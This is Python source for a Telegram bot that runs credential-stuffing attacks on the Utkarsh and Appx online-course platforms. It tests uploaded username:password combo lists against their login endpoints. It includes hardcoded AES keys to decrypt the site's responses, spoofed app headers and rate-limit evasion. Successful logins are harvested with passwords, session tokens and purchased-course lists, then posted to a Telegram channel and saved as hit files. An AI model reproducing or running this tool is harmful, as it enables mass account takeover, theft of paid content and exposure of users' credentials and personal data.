import requests
import asyncio
import os
import json
import re
import base64
import uuid
import time
from pyrogram import Client, filters

from Extractor import app

# ═══════════════════════════════════════════════════════════════
# 🔑 UTKARSH AES KEYS
# ═══════════════════════════════════════════════════════════════
UTK_KEY = b'%!$!%_$&!%F)&^!^'
UTK_IV = b'#*y*#2yJ*#$wJv*v'
UTK_TIMEOUT = 8

# ═══════════════════════════════════════════════════════════════
# 🔐 DECRYPT
# ═══════════════════════════════════════════════════════════════
def decrypt_utkarsh(enc_data):
    try:
        if not enc_data or not isinstance(enc_data, str): return None
        cleaned = enc_data.replace('MDE2MTA4NjQxMDI3NDUxNQ==', '==').replace(':', '==')
        raw = base64.b64decode(cleaned)
        from Crypto.Cipher import AES
        from Crypto.Util.Padding import unpad
        cipher = AES.new(UTK_KEY, AES.MODE_CBC, UTK_IV)
        dec = unpad(cipher.decrypt(raw), AES.block_size)
        return json.loads(dec.decode('utf-8'))
    except: return None

# ═══════════════════════════════════════════════════════════════
# 📤 SHARED: Channel ya Bot me bhejo
# ═══════════════════════════════════════════════════════════════
async def send_hit(m, msg, ch_id, is_ch):
    if is_ch:
        try:
            await app.send_message(ch_id, msg)
            return
        except: pass
    await m.reply_text(msg)

async def send_doc(m, path, cap, ch_id, is_ch):
    if is_ch:
        try:
            await app.send_document(ch_id, path, caption=cap)
            return
        except: pass
    await m.reply_document(path, caption=cap)

# ═══════════════════════════════════════════════════════════════
# 📦 UTKARSH HELPERS
# ═══════════════════════════════════════════════════════════════
def utk_parse(line):
    parts = line.strip().split(':')
    if len(parts) < 2: return None, None
    if len(parts) >= 3:
        url = parts[0].strip()
        u = parts[1].strip()
        p = ":".join(parts[2:]).strip()
        if "utkarsh" in url.lower() or "http" in url.lower():
            if "/" in u: u = u.split("/")[-1]
            if not u or not p: return None, None
            return u, p
    p = parts[-1].strip()
    u = parts[-2].strip()
    if "/" in u: u = u.split("/")[-1]
    if not u or not p or "utkarsh.com" in u: return None, None
    return u, p

def get_batches(raw):
    batches = []
    if not raw: return batches
    def info(item):
        if not isinstance(item, dict): return None
        for f in ['title','course_name','batch_name','name','course_title','plan_name','display_name']:
            if f in item and isinstance(item[f], str) and item[f].strip() and item[f].strip().lower() not in ['null','none','undefined','']:
                return item[f].strip()
        return None
    def walk(d):
        if isinstance(d, dict):
            n = info(d)
            if n: batches.append(n)
            for v in d.values():
                if isinstance(v, (dict, list)): walk(v)
        elif isinstance(d, list):
            for i in d: walk(i)
    walk(raw)
    s, r = set(), []
    for x in batches:
        if x not in s: s.add(x); r.append(x)
    return r

def utk_fetch_batches(session, headers):
    cookie = headers.get('cookie', '')
    csrf = cookie.split('csrf_name=')[1].split(';')[0].strip() if 'csrf_name=' in cookie else ''
    try:
        r = session.post("https://online.utkarsh.com/web/Profile/my_course", 
                       headers=headers, data={"type": "Batch", "csrf_name": csrf, "sort": "0"}, timeout=UTK_TIMEOUT)
        if r.status_code == 200:
            j = r.json()
            if "response" in j: j = decrypt_utkarsh(j["response"]) or j
            return get_batches(j)
    except: pass
    return []

def utk_check(mobile, password, idx, total):
    session = requests.Session()
    sid = str(uuid.uuid4()).replace('-', '')
    h = {
        'authority': 'online.utkarsh.com',
        'accept': 'application/json, text/javascript, */*; q=0.01',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'origin': 'https://online.utkarsh.com',
        'referer': 'https://online.utkarsh.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'x-requested-with': 'XMLHttpRequest',
        'cookie': f'ci_session={sid}'
    }
    try:
        tr = session.get('https://online.utkarsh.com/web/home/get_states', headers=h, timeout=UTK_TIMEOUT)
        token = tr.json().get("token")
        if not token:
            print(f"[UTK] [{idx}/{total}] ❌ Token error: {mobile}")
            return {"ok": False, "hit": False}
        h['cookie'] = f'csrf_name={token}; ci_session={sid}'
        print(f"[UTK] [{idx}/{total}] 🔑 Token OK: {mobile}")

        r = session.post("https://online.utkarsh.com/web/Auth/login", 
                        data={"csrf_name": token, "mobile": mobile, "password": password, 
                              "submit": "LogIn", "url": "0", "device_token": "null"}, 
                        headers=h, timeout=UTK_TIMEOUT)
        lj = decrypt_utkarsh(r.json().get("response", ""))

        if lj and lj.get("status") is True:
            data_obj = lj.get('data', {})
            name = data_obj.get('first_name', 'User')
            print(f"[UTK] [{idx}/{total}] ✅ Login OK: {mobile} | Name: {name}")
            batches = utk_fetch_batches(session, h)
            print(f"[UTK] [{idx}/{total}] 📦 Batches: {len(batches)} for {mobile}")
            if batches:
                print(f"[UTK] [{idx}/{total}] 🎯 HIT: {mobile}")
                return {"ok": True, "hit": True, "name": name, "batches": batches}
            else:
                print(f"[UTK] [{idx}/{total}] ⚠️ No Batch: {mobile}")
                return {"ok": True, "hit": False}
        else:
            msg = lj.get("message") if lj else "Wrong Pass"
            print(f"[UTK] [{idx}/{total}] ❌ {msg} | {mobile}")
            return {"ok": False, "hit": False}
    except Exception as e:
        print(f"[UTK] [{idx}/{total}] 🚫 Error: {mobile} | {str(e)}")
        return {"ok": False, "hit": False}
    finally:
        session.close()

# ═══════════════════════════════════════════════════════════════
# 🌐 APPX HELPERS
# ═══════════════════════════════════════════════════════════════
def appx_post(url, h, d): return requests.post(url, headers=h, data=d, timeout=30)
def appx_get(url, h): return requests.get(url, headers=h, timeout=30)

def get_keyword(url):
    url = url.replace("https://","").replace("http://","")
    return re.sub(r'(api|classx|appx)$', '', url.split('.')[0], flags=re.IGNORECASE)

def find_api(kw, db):
    for a in db:
        if kw.lower() in a['name'].lower():
            return a['api'].replace("https://","").replace("http://","")
    return None

# ═══════════════════════════════════════════════════════════════
# 🔄 1-MIN PROGRESS UPDATER
# ═══════════════════════════════════════════════════════════════
async def progress_updater(pm, stats, stop, fmt_func):
    while not stop.is_set():
        await asyncio.sleep(60)
        if not stop.is_set():
            try: await pm.edit_text(fmt_func(stats))
            except: pass

# ═══════════════════════════════════════════════════════════════
# 🚀 COMMAND: chk_utk
# ═══════════════════════════════════════════════════════════════
@app.on_message(filters.command(["chk_utk"]))
async def chk_utk(bot, m):
    cfile = await app.ask(m.chat.id, "📁 **Utkarsh Checker**\n\nUpload combo\nFormat: `id:pass` or `url:id:pass`", timeout=60)
    if not cfile.document:
        await m.reply("❌ File nahi mili.")
        return
    fpath = await bot.download_media(cfile.document.file_id, file_name=f"utk_{m.id}.txt")
    
    idx_r = await app.ask(m.chat.id, "Enter **Start Index** (default `0`):", timeout=30)
    try: si = int(idx_r.text.strip())
    except: si = 0

    ch_r = await app.ask(m.chat.id, "Enter **Channel ID** or `skip`:", timeout=30)
    ch_id = ch_r.text.strip()
    fwd = False
    if ch_id.lower() != 'skip':
        try: await app.get_chat(ch_id); fwd = True
        except: fwd = False

    try:
        with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
            lines = [l.strip() for l in f if l.strip()]
    except Exception as e:
        await m.reply(f"❌ Error: {e}")
        return
    finally:
        if os.path.exists(fpath): os.remove(fpath)

    if not lines: 
        await m.reply("❌ Empty file!")
        return
    if si >= len(lines):
        await m.reply("❌ Start index too high!")
        return

    combos = []
    for l in lines[si:]:
        mob, pas = utk_parse(l)
        if mob: combos.append((mob, pas))

    if not combos:
        await m.reply("❌ No valid combos!")
        return

    total = len(combos)
    print(f"\n[UTK] ============================== START ==============================")
    print(f"[UTK] Total: {total} | Start Index: {si}")
    print(f"[UTK] ====================================================================\n")

    st = {"done": 0, "hits": 0, "logins": 0, "total": total, "idx": si}
    stop = asyncio.Event()

    def fmt(s):
        return (
            f"🚀 **Utkarsh Running**\n\n"
            f"📊 Done: `{s['done']}/{s['total']}`\n"
            f"🎯 Batch Hits: `{s['hits']}`\n"
            f"⚠️ Login Only: `{s['logins']}`\n"
            f"❌ Failed: `{s['done'] - s['hits'] - s['logins']}`\n"
            f"⏳ Left: `{s['total'] - s['done']}`\n"
            f"📍 Index: `{s['idx']}`"
        )

    pm = await m.reply(fmt(st))
    up = asyncio.create_task(progress_updater(pm, st, stop, fmt))

    file_hits = []

    for i, (mob, pas) in enumerate(combos, 1):
        st["idx"] = si + i
        res = utk_check(mob, pas, i, total)
        
        if res["ok"] and res["hit"]:
            st["hits"] += 1
            b_list = "\n".join([f"• {b}" for b in res["batches"]])
            
            msg = (
                f"✅ **UTKARSH HIT**\n\n"
                f"📱 **ID:** `{mob}`\n"
                f"🔑 **Pass:** `{pas}`\n"
                f"👤 **Name:** `{res['name']}`\n\n"
                f"📚 **Batches ({len(res['batches'])}):**\n{b_list}"
            )
            
            file_hits.append(f"{mob}:{pas} | {res['name']} | Batches: {len(res['batches'])}")
            await send_hit(m, msg, ch_id, fwd)
            try: await pm.edit_text(fmt(st))
            except: pass
            
        elif res["ok"] and not res["hit"]:
            st["logins"] += 1
        
        st["done"] += 1
        if i < total:
            await asyncio.sleep(30)

    stop.set()
    try: up.cancel()
    except: pass

    print(f"\n[UTK] ============================== DONE ===============================")
    print(f"[UTK] Total: {total} | Hits: {st['hits']} | Logins: {st['logins']}")
    print(f"[UTK] ====================================================================\n")

    await pm.edit_text(
        f"✅ **Utkarsh Done**\n\n"
        f"📊 Total: `{total}`\n"
        f"🎯 Batch Hits: `{st['hits']}`\n"
        f"⚠️ Login Only: `{st['logins']}`\n"
        f"❌ Failed: `{total - st['hits'] - st['logins']}`"
    )

    if file_hits:
        hp = f"utk_hits_{m.id}.txt"
        with open(hp, "w", encoding="utf-8") as f: f.write("\n".join(file_hits))
        try: await send_doc(m, hp, f"📝 Utkarsh Batch Hits ({len(file_hits)})", ch_id, fwd)
        except: pass
        finally:
            if os.path.exists(hp): os.remove(hp)

    await m.reply("✅ Utkarsh Finished!")

# ═══════════════════════════════════════════════════════════════
# 🚀 COMMAND: chk_appx
# ═══════════════════════════════════════════════════════════════
@app.on_message(filters.command(["chk_appx"]))
async def chk_appx(bot, m):
    cfile = await app.ask(m.chat.id, "📁 **Appx Checker**\n\nUpload file\nFormat: `url:id:pass` or `id:pass`", timeout=60)
    if not cfile.document:
        await m.reply("❌ File nahi mili.")
        return
    fpath = await bot.download_media(cfile.document.file_id, file_name=f"appx_{m.id}.txt")

    mode_r = await app.ask(m.chat.id, "**Mode:**\n1. `Manual`\n2. `Smart`", timeout=30)
    mode = mode_r.text.strip().lower()

    idx_r = await app.ask(m.chat.id, "Enter **Start Index** (default `0`):", timeout=30)
    try: si = int(idx_r.text.strip())
    except: si = 0

    ch_r = await app.ask(m.chat.id, "Enter **Channel ID** or `skip`:", timeout=30)
    ch_id = ch_r.text.strip()
    fwd = False
    if ch_id.lower() != 'skip':
        try: await app.get_chat(ch_id); fwd = True
        except: fwd = False

    try:
        with open(fpath, "r", encoding="utf-8") as f:
            raw_lines = f.readlines()
        raw = raw_lines[si:]
    except Exception as e:
        await m.reply(f"❌ Error: {e}")
        return
    finally:
        if os.path.exists(fpath): os.remove(fpath)

    apis = {}
    unresolved = []

    if mode == "smart":
        if not os.path.exists('appxapis.json'):
            await m.reply("❌ `appxapis.json` nahi mili!")
            return
        with open('appxapis.json', 'r', encoding='utf-8') as f:
            db = json.load(f)
        await m.reply("🧠 Smart Mode...")
        for l in raw:
            l = l.strip()
            if not l: continue
            p = l.split(':')
            if len(p) >= 3:
                url, n, pas = p[0], p[1], ":".join(p[2:])
                api = find_api(get_keyword(url), db)
                if api:
                    apis.setdefault(api, []).append({"id": n.strip(), "pass": pas.strip()})
                else:
                    unresolved.append(l)
            else:
                unresolved.append(l)

    elif mode == "manual":
        api_r = await app.ask(m.chat.id, "Enter APIs (comma separated, no http://):\n`api1.com, api2.com`", timeout=60)
        api_list = [a.strip() for a in api_r.text.split(',') if a.strip()]
        creds = []
        for l in raw:
            l = l.strip()
            if not l: continue
            p = l.split(':')
            if len(p) >= 3: n, pas = p[1], ":".join(p[2:])
            elif len(p) == 2: n, pas = p[0], p[1]
            else: continue
            creds.append({"id": n.strip(), "pass": pas.strip()})
        for a in api_list: apis[a] = creds
    else:
        await m.reply("❌ Invalid mode.")
        return

    if not apis:
        await m.reply("❌ No valid API/ID found.")
        return

    api_keys = list(apis.keys())
    total_apis = len(api_keys)
    total_ids = sum(len(v) for v in apis.values())

    print(f"\n[APPX] ============================== START ==============================")
    print(f"[APPX] APIs: {total_apis} | Total IDs: {total_ids} | Mode: {mode}")
    print(f"[APPX] ====================================================================\n")

    st = {"done": 0, "hits": 0, "batches": 0, "total": total_ids, "idx": si, "api": ""}
    stop = asyncio.Event()

    def fmt(s):
        return (
            f"🚀 **Appx Running**\n\n"
            f"🌐 API: `{s['api']}`\n"
            f"📊 Done: `{s['done']}/{s['total']}`\n"
            f"🟢 Success: `{s['hits']}`\n"
            f"💰 Batches: `{s['batches']}`\n"
            f"❌ Failed: `{s['done'] - s['hits']}`\n"
            f"⏳ Left: `{s['total'] - s['done']}`\n"
            f"📍 Index: `{s['idx']}`"
        )

    pm = await m.reply(fmt(st))
    up = asyncio.create_task(progress_updater(pm, st, stop, fmt))

    hits = []
    batch_hits = []

    for ai, api in enumerate(api_keys, 1):
        creds = apis[api]
        api_total = len(creds)
        api_done = 0
        st["api"] = f"{ai}/{total_apis} {api}"
        print(f"[APPX] 🌐 API {ai}/{total_apis}: {api} | IDs: {api_total}")

        for cred in creds:
            n, p = cred["id"], cred["pass"]
            h = {
                "Host": api, "client-service": "Appx", "auth-key": "appxapi",
                "user-id": "-2", "authorization": "", "user_app_category": "",
                "language": "en", "device_type": "ANDROID",
                "content-type": "application/x-www-form-urlencoded",
                "accept-encoding": "gzip", "user-agent": "okhttp/4.9.1"
            }
            d = {"email": n, "password": p, "devicetoken": "", "mydeviceid": "b9ed63e5d2a"}

            for retry in range(3):
                try:
                    loop = asyncio.get_event_loop()
                    r1 = await loop.run_in_executor(None, appx_post, f"https://{api}/post/userLogin", h, d)

                    if r1.status_code == 429:
                        wait = 60 * (retry + 1)
                        left = total_ids - st["done"]
                        print(f"[APPX] ⚠️ RATE LIMIT | {api} | {n} | Retry {retry+1}/3 | Wait {wait}s | Left {left}")
                        await pm.edit_text(
                            f"⚠️ **RATE LIMIT**\n\n"
                            f"🌐 API: `{api}`\n"
                            f"👤 ID: `{n}`\n"
                            f"❌ Code: `429`\n"
                            f"🔄 Retry: `{retry+1}/3`\n"
                            f"⏳ Waiting: `{wait}s`\n"
                            f"📊 Left: `{left}` IDs\n\n"
                            f"⏸️ Paused. Auto-resuming..."
                        )
                        await asyncio.sleep(wait)
                        continue

                    j1 = r1.json()
                    if not j1 or not isinstance(j1, dict): 
                        print(f"[APPX] ❌ Invalid response: {n}@{api}")
                        break

                    if "data" in j1 and isinstance(j1["data"], dict) and "token" in j1["data"]:
                        tok = j1["data"]["token"]
                        h["authorization"] = tok
                        st["hits"] += 1
                        print(f"[APPX] ✅ Login OK: {n}@{api}")

                        r2 = await loop.run_in_executor(None, appx_get, f"https://{api}/get/mycourseweb?userid=", h)
                        try: j2 = r2.json()
                        except: j2 = {}

                        if j2 and isinstance(j2, dict) and j2.get("data"):
                            st["batches"] += 1
                            b_list = ""
                            for it in j2["data"]:
                                if "id" in it and "course_name" in it:
                                    b_list += f"• {it['id']} ☆ {it['course_name']}\n"
                                    print(f"[APPX] 🎯 BATCH: {it['id']} ☆ {it['course_name']} | {n}@{api}")
                            
                            msg = (
                                f"✅ **APPX HIT**\n\n"
                                f"📱 **ID:** `{n}`\n"
                                f"🔑 **Pass:** `{p}`\n"
                                f"🔑 **Token:** `{tok}`\n"
                                f"🌐 **API:** `{api}`\n\n"
                                f"📚 **Batches:**\n{b_list.strip()}"
                            )
                            
                            batch_hits.append(f"{n}:{p} | Token: {tok} | API: {api}")
                            await send_hit(m, msg, ch_id, fwd)
                            try: await pm.edit_text(fmt(st))
                            except: pass
                        else:
                            print(f"[APPX] ⚠️ No Batch: {n}@{api}")
                            hits.append(f"{n}:{p} | Token: {tok} | API: {api}")
                    else:
                        print(f"[APPX] ❌ Login Failed: {n}@{api}")
                    break
                except Exception as e:
                    print(f"[APPX] 🚫 Error: {n}@{api} | {str(e)}")
                    break

            api_done += 1
            st["done"] += 1
            st["idx"] = si + st["done"]

            if not (ai == total_apis and api_done == api_total):
                await asyncio.sleep(30)

        print(f"[APPX] 🌐 API Done: {api} | Hits: {st['hits']} | Batches: {st['batches']}\n")

    stop.set()
    try: up.cancel()
    except: pass

    print(f"\n[APPX] ============================== DONE ===============================")
    print(f"[APPX] Total: {st['done']} | Success: {st['hits']} | Batches: {st['batches']}")
    print(f"[APPX] ====================================================================\n")

    rpt = f"""📊 **APPX REPORT**

✅ Checked: `{st['done']}`
🟢 Success: `{st['hits']}`
🔴 Failed: `{st['done'] - st['hits']}`
💰 Batches: `{st['batches']}`
🈳 Login Only: `{st['hits'] - st['batches']}`"""
    if mode == "smart" and unresolved:
        rpt += f"\n⚠️ Unresolved: `{len(unresolved)}`"
    await pm.edit_text(rpt)

    files = []
    if hits:
        sp = f"appx_ok_{m.id}.txt"
        with open(sp, "w") as f: f.write("\n".join(hits))
        files.append(("📝 Appx Logins", sp))
    if batch_hits:
        bp = f"appx_batch_{m.id}.txt"
        with open(bp, "w") as f: f.write("\n".join(batch_hits))
        files.append(("📝 Appx Batches", bp))
    if unresolved:
        up_path = f"appx_fail_{m.id}.txt"
        with open(up_path, "w") as f: f.write("\n".join(unresolved))
        files.append(("📝 Appx Unresolved", up_path))

    for cap, fp in files:
        try: await send_doc(m, fp, cap, ch_id, fwd)
        except: pass
        finally:
            if os.path.exists(fp): os.remove(fp)

    await m.reply("✅ Appx Finished!")
